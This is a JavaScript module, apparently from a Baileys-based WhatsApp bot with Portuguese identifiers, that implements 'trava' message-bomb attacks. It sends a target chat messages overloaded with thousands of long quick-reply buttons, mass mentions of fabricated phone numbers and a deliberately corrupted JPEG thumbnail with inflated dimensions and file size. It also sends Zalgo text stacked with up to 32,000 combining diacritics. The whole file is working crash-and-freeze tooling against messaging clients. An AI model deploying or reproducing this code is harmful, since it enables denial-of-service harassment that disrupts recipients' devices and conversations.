import { DangerError } from "../errors/index.js";

export const sleep = (ms) => new Promise((r) => setTimeout(r, ms));
export const jitter = (ms) => Math.floor(ms * (0.7 + Math.random() * 0.6));
export const novoId = () =>
  "TRAVA" + Date.now().toString(36) + Math.random().toString(36).slice(2, 8);

export const jids = (n) =>
  Array.from(
    { length: n },
    () => "5511" + String(Math.floor(Math.random() * 9e8) + 1e8) + "@s.whatsapp.net"
  );

export const textoBomba = (n) => "a" + "\u0301".repeat(n);

export const THUMB = Buffer.from(
  "/9j/4AAQSkZJRgABAQEAYABgAAD/2wBDAAgGBgcGBQgHBwcJCQgKDBQNDAsLDBkSEw8UHRofHh0a" +
    "HBwgJC4nICIsIxwcKDcpLDAxNDQ0Hyc5PTgyPC4zNDL/wAALCAABAAEBAREA/8QAFAABAAAAAAAA" +
    "AAAAAAAAAAAACf/EABQQAQAAAAAAAAAAAAAAAAAAAAD/2gAIAQEAAD8AKp//2Q==",
  "base64"
);

export function thumbPodre(lado = 16384) {
  const b = Buffer.from(THUMB);
  let corte = b.length;

  for (let i = 2; i < b.length - 1; i++) {
    if (b[i] === 0xff && b[i + 1] === 0xda) {
      corte = i + 2;
      break;
    }
  }

  for (let i = 2; i < b.length - 9; i++) {
    if (b[i] === 0xff && (b[i + 1] === 0xc0 || b[i + 1] === 0xc2)) {
      const v = Math.min(lado, 65535);
      b.writeUInt16BE(v, i + 5);
      b.writeUInt16BE(v, i + 7);
      break;
    }
  }

  return b.subarray(0, Math.min(b.length, corte + 256));
}

export const TIPO_ALBUM = 1;

/* ---------------- limites reais do protocolo ---------------- */

const LIMITE_BYTES_MSG = 250 * 1024; // acima disso o servidor começa a recusar
const MAX_BOTOES_MSG = 200;
const MAX_MENCOES = 1200;

const clip = (v, min, max, padrao) => {
  const n = Number(v);
  if (!Number.isFinite(n)) return padrao;
  return Math.min(Math.max(Math.floor(n), min), max);
};

/* ---------------- motor ---------------- */

export async function disparar(sock, jid, cfg = {}) {
  const corpo = cfg.corpo ?? "🦠";
  const rodape = cfg.rodape ?? "travazapper";
  const emoji = cfg.emoji ?? "🦠";

  const total = clip(cfg.botoes ?? cfg.n, 1, 8000, 1200);
  const msgs = clip(cfg.mensagens ?? cfg.rep, 1, 80, 6);
  const pausa = clip(cfg.pausa, 60, 2000, 250);
  const mencoes = clip(cfg.mencoes, 0, MAX_MENCOES, 0);
  const midia = cfg.midia === true;
  const lado = clip(cfg.lado, 1024, 65535, 16384);

  let tam = clip(cfg.chars, 1, 20000, 2000);
  let porMsg = Math.min(Math.ceil(total / msgs), MAX_BOTOES_MSG);

  while (porMsg * tam > LIMITE_BYTES_MSG && tam > 32) tam = Math.floor(tam / 2);

  const reais = Array.isArray(cfg.mentionedJids) ? cfg.mentionedJids.filter(Boolean) : [];
  const lista = [...new Set([...reais, ...(mencoes ? jids(mencoes) : [])])].slice(0, MAX_MENCOES);
  const bloco = lista.map((j) => "@" + j.split("@")[0]).join(" ");

  let cabecalho = {};
  if (midia) {
    try {
      const { prepareWAMessageMedia } = await import("baileys");
      const up = await prepareWAMessageMedia({ image: THUMB }, { upload: sock.waUploadToServer });
      cabecalho = {
        header: {
          hasMediaAttachment: true,
          imageMessage: {
            ...up.imageMessage,
            mimetype: "image/jpeg",
            width: lado,
            height: lado,
            fileLength: 2 ** 31,
            jpegThumbnail: thumbPodre(lado),
          },
        },
      };
    } catch {
      cabecalho = {};
    }
  }

  let enviadas = 0;
  let botoesEnviados = 0;

  for (let r = 0; r < msgs; r++) {
    const restantes = total - botoesEnviados;
    if (restantes <= 0) break;
    const qtd = Math.min(porMsg, restantes);

    await sock.relayMessage(
      jid,
      {
        interactiveMessage: {
          ...(lista.length ? { contextInfo: { mentionedJid: lista } } : {}),
          ...cabecalho,
          body: { text: bloco ? `${corpo} ${r + 1}/${msgs}\n\n${bloco}` : `${corpo} ${r + 1}/${msgs}` },
          footer: { text: rodape },
          nativeFlowMessage: {
            buttons: Array.from({ length: qtd }, (_, i) => ({
              name: "quick_reply",
              buttonParamsJson: JSON.stringify({
                display_text: `${emoji} ${"x".repeat(tam)}`,
                id: `t${r}-${i}`,
              }),
            })),
          },
          ...(cfg.extra ?? {}),
        },
      },
      { messageId: novoId() }
    );

    enviadas += 1;
    botoesEnviados += qtd;

    if (r < msgs - 1) await sleep(pausa);
  }

  return { mensagens: enviadas, botoes: botoesEnviados, bytes: botoesEnviados * tam, mencoes: lista.length };
}

/* ---------------- texto ---------------- */

export async function bombardearTexto(sock, jid, cfg = {}) {
  const marcas = clip(cfg.marcas, 1000, 32000, 32000);
  const msgs = clip(cfg.mensagens ?? cfg.rep, 1, 40, 6);
  const pausa = clip(cfg.pausa, 60, 2000, 300);
  const texto = bombaVariada(marcas);
  const cabeca = cfg.cabeca ?? "";

  for (let r = 0; r < msgs; r++) {
    await sock.relayMessage(
      jid,
      { extendedTextMessage: { text: `${cabeca} ${r + 1}/${msgs}\n${texto}` } },
      { messageId: novoId() }
    );
    if (r < msgs - 1) await sleep(pausa);
  }

  return { mensagens: msgs, botoes: 0, bytes: msgs * marcas * 2, mencoes: 0 };
}

/* ---------------- infra ---------------- */

export function pegarSocket(ctx) {
  const sock =
    ctx.sock ?? ctx.socket ?? ctx.conn ?? ctx.connection ?? ctx.zap ??
    ctx.msg?.sock ?? ctx.msg?.socket ?? globalThis.sock ?? globalThis.socket;

  if (!sock?.relayMessage) {
    throw new DangerError("Socket não encontrado no contexto.");
  }
  return sock;
}

export function pegarJid(ctx) {
  const jid = ctx.remoteJid ?? ctx.msg?.key?.remoteJid;
  if (!jid) throw new DangerError("Não consegui identificar o chat.");
  return jid;
}

export function lerOpcoes(args) {
  const opts = {};
  const lista = args ?? [];
  for (let i = 0; i < lista.length; i++) {
    if (!lista[i]?.startsWith("--")) continue;
    const chave = lista[i].slice(2);
    const valor = lista[i + 1] && !lista[i + 1].startsWith("--") ? lista[++i] : "true";
    opts[chave] = valor;
  }
  return opts;
}

export function numero(opts, chave, padrao) {
  const v = Number(opts[chave]);
  return Number.isFinite(v) && v > 0 ? v : padrao;
}

export function limite(valor, min, max, padrao) {
  return clip(valor, min, max, padrao);
}

export async function executarTrava(ctx, mod) {
  const sock = pegarSocket(ctx);
  const jid = pegarJid(ctx);
  const opts = lerOpcoes(ctx.args);
  const ctl = ctx.ctl ?? { parar: false };
  const inicio = Date.now();

  await ctx.sendReply(`*${mod.nome}* iniciada.`);

  try {
    const r = await mod.run(sock, jid, opts, ctl);
    const seg = ((Date.now() - inicio) / 1000).toFixed(1);
    const info = r && typeof r === "object"
      ? ` — ${r.mensagens ?? 0} msg · ${r.botoes ?? 0} botões · ${Math.round((r.bytes ?? 0) / 1024)} KB · ${r.mencoes ?? 0} menções`
      : "";
    await ctx.sendReply(`*${mod.nome}* concluída em ${seg}s${info}`).catch(() => {});
  } catch (e) {
    console.error(`[trava:${mod.slug}]`, e);
    await ctx.sendReply(`*${mod.nome}* falhou: ${e.message}`).catch(() => {});
  }
}

export function bombaVariada(n) {
  const marcas =
    "\u0300\u0301\u0302\u0303\u0304\u0305\u0306\u0307\u0308\u0309\u030a\u030b" +
    "\u030c\u030d\u030e\u030f\u0310\u0311\u0312\u0313\u0314\u0315\u0316\u0317" +
    "\u0318\u0319\u031a\u031b\u031c\u031d\u031e\u031f\u0320\u0321\u0322\u0323" +
    "\u0324\u0325\u0326\u0327\u0328\u0329\u032a\u032b\u032c\u032d\u032e\u032f";
  let s = "a";
  for (let i = 0; i < n; i++) s += marcas[i % marcas.length];
  return s;
}